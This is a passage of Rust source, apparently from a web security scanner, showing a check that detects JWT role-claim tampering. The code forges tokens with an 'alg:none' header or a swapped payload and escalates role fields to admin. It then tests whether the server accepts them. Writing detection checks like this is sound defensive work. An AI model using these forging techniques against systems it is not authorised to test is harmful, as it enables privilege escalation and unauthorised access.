                        remediation: rule.remediation.clone(),
                        references: rule.references.clone(),
                    });
                    return findings;
                }
            }
        }
    }

    findings
}

// ── JWT Role / Permission Claim Tampering ─────────────────────────────────

async fn check_jwt_role_tamper(
    client: &Client,
    base_url: &Url,
    crawled_urls: &[Url],
    rule: &Rule,
    max_body_bytes: usize,
) -> Vec<ScanFinding> {
    let mut findings = Vec::new();

    let jwt_regex = regex_jwt();

    // Probe pages for JWTs in Set-Cookie or response body
    let mut candidates: Vec<&Url> = vec![base_url];
    candidates.extend(crawled_urls.iter().take(8));

    for url in candidates {
        // Make request and collect response headers + body
        let Ok(resp) = client.get(url.as_str()).send().await else {
            continue;
        };
        let headers = resp.headers().clone();

        // Try to find JWT in Set-Cookie headers
        let mut found_jwt: Option<String> = None;
        let mut jwt_source = String::new();

        for (hname, hval) in &headers {
            if hname.as_str().eq_ignore_ascii_case("set-cookie") {
                let cookie_str = hval.to_str().unwrap_or("");
                if let Some(m) = jwt_regex.find(cookie_str) {
                    found_jwt = Some(m.as_str().to_string());
                    let cookie_name = cookie_str.split('=').next().unwrap_or("cookie");
                    jwt_source = format!("Set-Cookie: {cookie_name}");
                    break;
                }
            }
        }

        // Fall back to body
        if found_jwt.is_none() {
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            if let Some(m) = jwt_regex.find(&body[..cap]) {
                found_jwt = Some(m.as_str().to_string());
                jwt_source = "response body".to_string();
            }
        }

        let Some(jwt) = found_jwt else { continue };

        let parts: Vec<&str> = jwt.splitn(3, '.').collect();
        if parts.len() != 3 {
            continue;
        }

        // Decode payload
        let Ok(payload_bytes) = base64_url_decode(parts[1]) else {
            continue;
        };
        let Ok(payload_str) = String::from_utf8(payload_bytes) else {
            continue;
        };
        let Ok(mut payload) = serde_json::from_str::<serde_json::Value>(&payload_str) else {
            continue;
        };

        // Modify role/privilege fields
        if !tamper_jwt_roles(&mut payload) {
            continue;
        }

        let new_payload_b64 = base64_url_encode(payload.to_string().as_bytes());

        // Technique A: alg:none — no signature required
        let none_header = base64_url_encode(b"{\"alg\":\"none\",\"typ\":\"JWT\"}");
        let tampered_none = format!("{none_header}.{new_payload_b64}.");

        // Technique B: keep original header + sig, only swap payload (detects missing sig check)
        let tampered_payload_swap = format!("{}.{new_payload_b64}.{}", parts[0], parts[2]);

        // Get baseline response for comparison
        let Ok(baseline) = client.get(url.as_str()).send().await else {
            continue;
        };
        let baseline_status = baseline.status().as_u16();
        let baseline_body = baseline.text().await.unwrap_or_default();

        for (tampered, technique) in &[
            (tampered_none, "alg:none with escalated role claims"),
            (
                tampered_payload_swap,
                "original header/sig, modified payload",
            ),
        ] {
            // Try as Authorization: Bearer
            let Ok(resp) = client
                .get(url.as_str())
                .header("Authorization", format!("Bearer {tampered}"))
                .send()
                .await
            else {
                continue;
            };

            let status = resp.status().as_u16();
            let body = resp.text().await.unwrap_or_default();
            let cap = body.len().min(max_body_bytes);
            let body_str = &body[..cap];

            // Flag if tampered JWT is accepted (200) and returns different/more content
            let content_grew = body_str.len() > baseline_body.len() + 100;
            let new_admin_content = body_str.to_lowercase().contains("admin")
                && !baseline_body.to_lowercase().contains("admin");

            if status == 200 && (content_grew || new_admin_content) {
                findings.push(ScanFinding {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    severity: rule.severity.clone(),
                    confidence: "medium".to_string(),
                    url: url.to_string(),
                    parameter: Some("Authorization: Bearer (tampered JWT)".to_string()),
                    location: format!("JWT found in {jwt_source}"),
                    evidence: format!(
                        "JWT role tampering ({technique}): modified JWT accepted, response differs from baseline (baseline: {baseline_status}/{} bytes, tampered: {status}/{} bytes)",
                        baseline_body.len(),
                        body_str.len()
                    ),
                    remediation: rule.remediation.clone(),
                    references: rule.references.clone(),
                });
                return findings;
            }
        }
    }

    findings
}

fn tamper_jwt_roles(payload: &mut serde_json::Value) -> bool {
    let mut modified = false;
    let role_fields = [
        "role",
        "roles",
        "group",
        "groups",
        "permission",
        "permissions",
        "scope",
        "scopes",
        "access_level",
        "privilege",
        "type",
        "user_type",
    ];
    let bool_priv_fields = [
        "isAdmin",
        "is_admin",
        "admin",
        "superuser",
        "is_superuser",
        "privileged",
    ];

    if let Some(obj) = payload.as_object_mut() {
        for field in &role_fields {
            if let Some(val) = obj.get_mut(*field) {
                if val.is_string() {
                    *val = serde_json::Value::String("admin".to_string());
                    modified = true;
                } else if val.is_array() {
                    *val = serde_json::json!(["admin"]);
                    modified = true;
                } else if val.is_number() {
                    *val = serde_json::Value::Number(9999.into());
                    modified = true;
                }
            }
        }
        for field in &bool_priv_fields {
            if let Some(val) = obj.get_mut(*field) {
                if val.is_boolean() {
                    *val = serde_json::Value::Bool(true);
                    modified = true;
                }
            }
        }
        // If no privilege fields found, inject them
        if !modified {
            obj.insert("role".to_string(), serde_json::json!("admin"));
            obj.insert("isAdmin".to_string(), serde_json::json!(true));
            modified = true;
        }
    }

    modified
}
